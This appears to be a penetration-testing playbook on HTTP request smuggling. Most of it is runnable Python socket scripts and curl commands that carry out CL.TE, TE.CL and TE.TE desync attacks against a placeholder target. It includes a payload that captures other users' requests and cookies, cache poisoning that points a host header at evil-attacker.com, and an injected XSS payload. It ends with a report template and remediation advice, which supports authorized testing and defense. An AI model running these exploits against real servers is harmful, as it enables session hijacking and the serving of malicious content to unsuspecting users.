# Advanced HTTP Request Smuggling

## Overview
HTTP request smuggling exploits discrepancies in how front-end (reverse proxy, CDN, load balancer) and back-end servers parse HTTP request boundaries. When the front-end and back-end disagree on where one request ends and the next begins, an attacker can "smuggle" a hidden request that gets prepended to the next legitimate user's request. This leads to cache poisoning, credential hijacking, request routing manipulation, and security control bypass. This playbook covers CL.TE, TE.CL, and TE.TE desync techniques with detection and exploitation methodologies.

## Prerequisites

```bash
# Tools and setup needed
curl --version
python3 --version
pip install requests h2 urllib3
nuclei -version
# smuggler.py
git clone https://github.com/defparam/smuggler.git /opt/smuggler 2>/dev/null
# http-request-smuggler (Burp extension concepts replicated via raw sockets)
```

---

## Phase 1: Detect Front-End / Back-End Architecture

```bash
# Fingerprint the proxy/CDN layer and back-end server

# Check response headers for proxy indicators
curl -s -I "https://TARGET/" | \
  grep -iE "server|via|x-served-by|x-cache|x-forwarded|cf-ray|x-amz|x-varnish|x-proxy|front-end" | \
  tee /workspace/output/TARGET_smuggle_headers.txt

# Identify technology stack
curl -s -I "https://TARGET/" | tee -a /workspace/output/TARGET_smuggle_headers.txt

# Test for HTTP/2 support (front-end)
curl -s -I --http2 "https://TARGET/" 2>&1 | head -5 | \
  tee -a /workspace/output/TARGET_smuggle_headers.txt

# Check how the server handles ambiguous headers
# Duplicate Content-Length
python3 << 'PYEOF' | tee /workspace/output/TARGET_smuggle_detect.txt
import socket
import ssl

host = "TARGET"
port = 443

req = (
    f"POST / HTTP/1.1\r\n"
    f"Host: {host}\r\n"
    f"Content-Length: 6\r\n"
    f"Content-Length: 0\r\n"
    f"Connection: close\r\n"
    f"\r\n"
    f"X"
)

ctx = ssl.create_default_context()
ctx.check_hostname = False
ctx.verify_mode = ssl.CERT_NONE

sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
sock = ctx.wrap_socket(sock, server_hostname=host)
sock.settimeout(10)
sock.connect((host, port))
sock.send(req.encode())

response = b""
try:
    while True:
        data = sock.recv(4096)
        if not data:
            break
        response += data
except:
    pass
sock.close()

print("=== Duplicate Content-Length Test ===")
print(response.decode(errors='replace')[:500])
PYEOF
```

---

## Phase 2: CL.TE Desync Detection & Exploitation

```bash
# CL.TE: Front-end uses Content-Length, back-end uses Transfer-Encoding

# Detection: send a request where CL and TE disagree
# If back-end processes Transfer-Encoding, the smuggled part becomes a new request
python3 << 'PYEOF' | tee /workspace/output/TARGET_smuggle_clte.txt
import socket
import ssl
import time

host = "TARGET"
port = 443

# CL.TE detection payload
# Front-end reads 13 bytes of body (Content-Length: 13)
# Back-end uses Transfer-Encoding: chunked and sees a 0-length chunk (end)
# followed by a smuggled partial request
payload = (
    f"POST / HTTP/1.1\r\n"
    f"Host: {host}\r\n"
    f"Content-Type: application/x-www-form-urlencoded\r\n"
    f"Content-Length: 35\r\n"
    f"Transfer-Encoding: chunked\r\n"
    f"\r\n"
    f"0\r\n"
    f"\r\n"
    f"GET /404test HTTP/1.1\r\n"
    f"Foo: x"
)

ctx = ssl.create_default_context()
ctx.check_hostname = False
ctx.verify_mode = ssl.CERT_NONE

sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
sock = ctx.wrap_socket(sock, server_hostname=host)
sock.settimeout(10)
sock.connect((host, port))
sock.send(payload.encode())

time.sleep(2)

# Send a normal follow-up request on the same connection
follow_up = (
    f"GET / HTTP/1.1\r\n"
    f"Host: {host}\r\n"
    f"Connection: close\r\n"
    f"\r\n"
)
sock.send(follow_up.encode())

response = b""
try:
    while True:
        data = sock.recv(4096)
        if not data:
            break
        response += data
except:
    pass
sock.close()

decoded = response.decode(errors='replace')
print("=== CL.TE Detection ===")
print(decoded[:1000])

if "404" in decoded.split("HTTP/1.1")[-1][:20] if "HTTP/1.1" in decoded else "":
    print("\n[!] CL.TE DESYNC CONFIRMED: Follow-up request returned 404 (smuggled GET /404test)")
PYEOF

# CL.TE exploitation: capture another user's request
python3 << 'PYEOF' | tee -a /workspace/output/TARGET_smuggle_clte.txt
import socket
import ssl
import time

host = "TARGET"
port = 443

# Smuggle a POST to a logging/storage endpoint that captures the next request
smuggled_body = (
    f"POST /api/store HTTP/1.1\r\n"
    f"Host: {host}\r\n"
    f"Content-Type: application/x-www-form-urlencoded\r\n"
    f"Content-Length: 200\r\n"
    f"\r\n"
    f"data="
)

chunk_data = f"0\r\n\r\n{smuggled_body}"
content_length = len(chunk_data)

payload = (
    f"POST / HTTP/1.1\r\n"
    f"Host: {host}\r\n"
    f"Content-Type: application/x-www-form-urlencoded\r\n"
    f"Content-Length: {content_length}\r\n"
    f"Transfer-Encoding: chunked\r\n"
    f"\r\n"
    f"{chunk_data}"
)

ctx = ssl.create_default_context()
ctx.check_hostname = False
ctx.verify_mode = ssl.CERT_NONE

sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
sock = ctx.wrap_socket(sock, server_hostname=host)
sock.settimeout(15)
sock.connect((host, port))
sock.send(payload.encode())

print("[*] CL.TE smuggle sent — next user's request will be captured as POST body")
print("[*] Check /api/store for captured request data containing victim's cookies/headers")

response = b""
try:
    while True:
        data = sock.recv(4096)
        if not data:
            break
        response += data
except:
    pass
sock.close()
print(response.decode(errors='replace')[:500])
PYEOF
```

---

## Phase 3: TE.CL Desync Detection & Exploitation

```bash
# TE.CL: Front-end uses Transfer-Encoding, back-end uses Content-Length

python3 << 'PYEOF' | tee /workspace/output/TARGET_smuggle_tecl.txt
import socket
import ssl
import time

host = "TARGET"
port = 443

# TE.CL detection payload
# Front-end reads chunked encoding (sees complete request)
# Back-end reads Content-Length: 4 (only reads "5c\r\n")
# leaving the rest as the start of the next request
inner_request = (
    f"GET /404test HTTP/1.1\r\n"
    f"Host: {host}\r\n"
    f"Content-Type: application/x-www-form-urlencoded\r\n"
    f"Content-Length: 10\r\n"
    f"\r\n"
    f"x=1"
)

chunk_size = hex(len(inner_request))[2:]

payload = (
    f"POST / HTTP/1.1\r\n"
    f"Host: {host}\r\n"
    f"Content-Type: application/x-www-form-urlencoded\r\n"
    f"Content-Length: 4\r\n"
    f"Transfer-Encoding: chunked\r\n"
    f"\r\n"
    f"{chunk_size}\r\n"
    f"{inner_request}\r\n"
    f"0\r\n"
    f"\r\n"
)

ctx = ssl.create_default_context()
ctx.check_hostname = False
ctx.verify_mode = ssl.CERT_NONE

sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
sock = ctx.wrap_socket(sock, server_hostname=host)
sock.settimeout(10)
sock.connect((host, port))
sock.send(payload.encode())

time.sleep(3)

follow_up = (
    f"GET / HTTP/1.1\r\n"
    f"Host: {host}\r\n"
    f"Connection: close\r\n"
    f"\r\n"
)
sock.send(follow_up.encode())

response = b""
try:
    while True:
        data = sock.recv(4096)
        if not data:
            break
        response += data
except:
    pass
sock.close()

decoded = response.decode(errors='replace')
print("=== TE.CL Detection ===")
print(decoded[:1000])
PYEOF
```

---

## Phase 4: TE.TE Desync — Transfer-Encoding Obfuscation

```bash
# TE.TE: Both servers support Transfer-Encoding, but one can be confused
# by obfuscated TE headers into falling back to Content-Length

python3 << 'PYEOF' | tee /workspace/output/TARGET_smuggle_tete.txt
import socket
import ssl

host = "TARGET"
port = 443

# Various Transfer-Encoding obfuscation techniques
obfuscations = [
    "Transfer-Encoding: xchunked",
    "Transfer-Encoding : chunked",
    "Transfer-Encoding: chunked\r\nTransfer-Encoding: x",
    "Transfer-Encoding:\tchunked",
    "Transfer-Encoding: chunked\r\nTransfer-encoding: x",
    " Transfer-Encoding: chunked",
    "X: x\r\nTransfer-Encoding: chunked",
    "Transfer-Encoding\n: chunked",
    "Transfer-Encoding: chunk",
]

ctx = ssl.create_default_context()
ctx.check_hostname = False
ctx.verify_mode = ssl.CERT_NONE

for i, te_header in enumerate(obfuscations):
    print(f"\n--- Test {i+1}: {te_header.strip()[:60]} ---")
    
    payload = (
        f"POST / HTTP/1.1\r\n"
        f"Host: {host}\r\n"
        f"Content-Type: application/x-www-form-urlencoded\r\n"
        f"Content-Length: 4\r\n"
        f"{te_header}\r\n"
        f"\r\n"
        f"5c\r\n"
        f"GPOST / HTTP/1.1\r\n"
        f"Content-Type: application/x-www-form-urlencoded\r\n"
        f"Content-Length: 15\r\n"
        f"\r\n"
        f"x=1\r\n"
        f"0\r\n"
        f"\r\n"
    )
    
    try:
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        sock = ctx.wrap_socket(sock, server_hostname=host)
        sock.settimeout(5)
        sock.connect((host, port))
        sock.send(payload.encode())
        
        response = sock.recv(4096)
        status = response.decode(errors='replace').split('\r\n')[0]
        print(f"  Response: {status}")
        sock.close()
    except Exception as e:
        print(f"  Error: {e}")
PYEOF
```

---

## Phase 5: Cache Poisoning via Request Smuggling

```bash
# Use smuggling to poison the web cache with malicious content

python3 << 'PYEOF' | tee /workspace/output/TARGET_smuggle_cache_poison.txt
import socket
import ssl
import time

host = "TARGET"
port = 443

# Smuggle a request that returns attacker-controlled content
# for a URL that gets cached and served to other users
smuggled = (
    f"GET /static/app.js HTTP/1.1\r\n"
    f"Host: evil-attacker.com\r\n"
    f"\r\n"
)

chunk_data = f"0\r\n\r\n{smuggled}"
content_length = len(chunk_data)

payload = (
    f"POST / HTTP/1.1\r\n"
    f"Host: {host}\r\n"
    f"Content-Type: application/x-www-form-urlencoded\r\n"
    f"Content-Length: {content_length}\r\n"
    f"Transfer-Encoding: chunked\r\n"
    f"\r\n"
    f"{chunk_data}"
)

ctx = ssl.create_default_context()
ctx.check_hostname = False
ctx.verify_mode = ssl.CERT_NONE

sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
sock = ctx.wrap_socket(sock, server_hostname=host)
sock.settimeout(10)
sock.connect((host, port))
sock.send(payload.encode())

time.sleep(1)
response = b""
try:
    while True:
        data = sock.recv(4096)
        if not data:
            break
        response += data
except:
    pass
sock.close()

print("=== Cache Poisoning via Smuggling ===")
print(response.decode(errors='replace')[:500])
print("\n[*] Check if https://TARGET/static/app.js now serves poisoned content")
PYEOF

# Verify cache state
sleep 2
curl -s "https://TARGET/static/app.js" | head -20 | \
  tee -a /workspace/output/TARGET_smuggle_cache_poison.txt

# Repeat smuggling with XSS payload in response
python3 << 'PYEOF' | tee -a /workspace/output/TARGET_smuggle_cache_poison.txt
import socket, ssl

host = "TARGET"
port = 443

# Smuggle a response split with injected content
smuggled = (
    f"GET /page HTTP/1.1\r\n"
    f"Host: {host}\r\n"
    f"X-Injected: </script><script>alert(document.domain)</script>\r\n"
    f"\r\n"
)

chunk_data = f"0\r\n\r\n{smuggled}"

payload = (
    f"POST / HTTP/1.1\r\n"
    f"Host: {host}\r\n"
    f"Content-Length: {len(chunk_data)}\r\n"
    f"Transfer-Encoding: chunked\r\n"
    f"\r\n"
    f"{chunk_data}"
)

ctx = ssl.create_default_context()
ctx.check_hostname = False
ctx.verify_mode = ssl.CERT_NONE

sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
sock = ctx.wrap_socket(sock, server_hostname=host)
sock.settimeout(10)
sock.connect((host, port))
sock.send(payload.encode())
print("[*] XSS cache poison smuggle sent")
sock.close()
PYEOF
```

---

## Phase 6: Automated Detection & Tooling

```bash
# Use smuggler.py for automated detection
cd /opt/smuggler && python3 smuggler.py -u "https://TARGET/" -v | \
  tee /workspace/output/TARGET_smuggler_auto.txt

# Nuclei HTTP smuggling templates
nuclei -u "https://TARGET" \
  -t /root/nuclei-templates/http/vulnerabilities/generic/http-smuggling*.yaml \
  -o /workspace/output/TARGET_nuclei_smuggle.txt

# Timing-based detection with curl
# CL.TE timing: if back-end uses TE, a short CL with chunked body times out
START=$(date +%s%N)
curl -s -X POST "https://TARGET/" \
  -H "Content-Type: application/x-www-form-urlencoded" \
  -H "Content-Length: 6" \
  -H "Transfer-Encoding: chunked" \
  -d $'0\r\n\r\nG' \
  -m 10 -o /dev/null 2>/dev/null
END=$(date +%s%N)
ELAPSED=$(( (END - START) / 1000000 ))
echo "CL.TE timing test: ${ELAPSED}ms" | tee /workspace/output/TARGET_smuggle_timing.txt
if [ "$ELAPSED" -gt 5000 ]; then
  echo "POTENTIAL CL.TE DESYNC: Response delayed (back-end waiting for more data)" | \
    tee -a /workspace/output/TARGET_smuggle_timing.txt
fi

# TE.CL timing test
START=$(date +%s%N)
curl -s -X POST "https://TARGET/" \
  -H "Content-Type: application/x-www-form-urlencoded" \
  -H "Content-Length: 100" \
  -H "Transfer-Encoding: chunked" \
  -d $'0\r\n\r\n' \
  -m 10 -o /dev/null 2>/dev/null
END=$(date +%s%N)
ELAPSED=$(( (END - START) / 1000000 ))
echo "TE.CL timing test: ${ELAPSED}ms" | tee -a /workspace/output/TARGET_smuggle_timing.txt
if [ "$ELAPSED" -gt 5000 ]; then
  echo "POTENTIAL TE.CL DESYNC: Response delayed (back-end waiting for CL bytes)" | \
    tee -a /workspace/output/TARGET_smuggle_timing.txt
fi
```

---

## Report Template

```
Target: TARGET
Assessment Date: <DATE>
Vulnerability: HTTP Request Smuggling
Severity: Critical
Desync Type: <CL.TE / TE.CL / TE.TE>
Front-End: <CDN/Proxy technology>
Back-End: <Server technology>
Evidence:
  - /workspace/output/TARGET_smuggle_clte.txt (CL.TE desync proof)
  - /workspace/output/TARGET_smuggle_tecl.txt (TE.CL desync proof)
  - /workspace/output/TARGET_smuggle_tete.txt (TE.TE obfuscation results)
  - /workspace/output/TARGET_smuggle_cache_poison.txt (cache poisoning via smuggling)
  - /workspace/output/TARGET_smuggle_timing.txt (timing-based detection)
Impact:
  - Cache poisoning — serving malicious content to all users
  - Credential hijacking — capturing other users' requests (cookies, auth headers)
  - Security control bypass — bypassing WAF, IP restrictions, authentication
  - Request routing manipulation — accessing internal endpoints
Remediation:
  - Normalize HTTP parsing between front-end and back-end (use HTTP/2 end-to-end)
  - Configure front-end to reject ambiguous requests (dual Content-Length, CL+TE)
  - Disable Transfer-Encoding if not needed
  - Use HTTP/2 for back-end connections where possible
  - Ensure the front-end normalizes chunked encoding before forwarding
  - Implement request timeout and size limits on the back-end
```
